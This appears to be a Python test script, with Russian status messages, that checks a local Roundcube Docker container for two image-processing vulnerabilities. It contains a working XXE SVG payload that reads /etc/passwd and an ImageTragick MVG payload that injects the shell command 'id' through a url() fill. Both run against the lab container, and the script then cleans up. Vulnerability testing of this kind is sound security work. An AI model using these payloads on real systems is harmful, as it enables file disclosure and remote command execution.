#!/usr/bin/env python3
import subprocess

CONTAINER = "roundcube_test"

def docker_exec(cmd):
    result = subprocess.run(
        ["wsl", "docker", "exec", CONTAINER, "sh", "-c", cmd],
        capture_output=True, text=True
    )
    return result.stdout, result.returncode

print("[*] Тест 1: Создаю crafted SVG с XXE payload...")

svg_xxe = '''<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [
<!ENTITY xxe SYSTEM "file:///etc/passwd">
]>
<svg xmlns="http://www.w3.org/2000/svg" width="100" height="100">
<text x="10" y="20">&xxe;</text>
</svg>'''

cmd = f"echo '{svg_xxe}' > /tmp/xxe_test.svg"
out, code = docker_exec(cmd)
print(f"[+] SVG создан: /tmp/xxe_test.svg")

print("\n[*] Тест 2: Обработка через Imagick...")
test_imagick = r"""
php -r '
$img = new Imagick("/tmp/xxe_test.svg");
echo "Size: " . $img->getImageWidth() . "x" . $img->getImageHeight() . "\n";
$img->setImageFormat("png");
$img->writeImage("/tmp/output.png");
echo "Converted to PNG\n";
'
"""
out, code = docker_exec(test_imagick)
print(out)

print("\n[*] Тест 3: Проверяю /etc/passwd в output...")
check = docker_exec("strings /tmp/output.png | grep root")[0]
if "root" in check:
    print("[!!!] XXE РАБОТАЕТ! /etc/passwd в изображении!")
    print(check[:200])
else:
    print("[+] XXE заблокирован (LIBXML_NONET)")

print("\n[*] Тест 4: ImageMagick command execution (ImageTragick)...")

imagetragick = '''push graphic-context
viewbox 0 0 640 480
fill 'url(https://example.com/x.jpg"|id > /tmp/imagetragick")'
pop graphic-context'''

docker_exec(f"echo '{imagetragick}' > /tmp/exploit.mvg")
print("[+] Payload создан: /tmp/exploit.mvg")

test_mvg = 'convert /tmp/exploit.mvg /tmp/out.png 2>&1 || echo FAILED'
out, code = docker_exec(test_mvg)
print(f"Convert result: {out[:300]}")

result = docker_exec("cat /tmp/imagetragick 2>/dev/null || echo NOT_EXECUTED")[0]
if "uid=" in result:
    print("[!!!] IMAGETRAGICK РАБОТАЕТ! RCE!")
    print(result)
else:
    print("[+] ImageTragick заблокирован")

docker_exec("rm -f /tmp/*.svg /tmp/*.mvg /tmp/*.png /tmp/imagetragick")

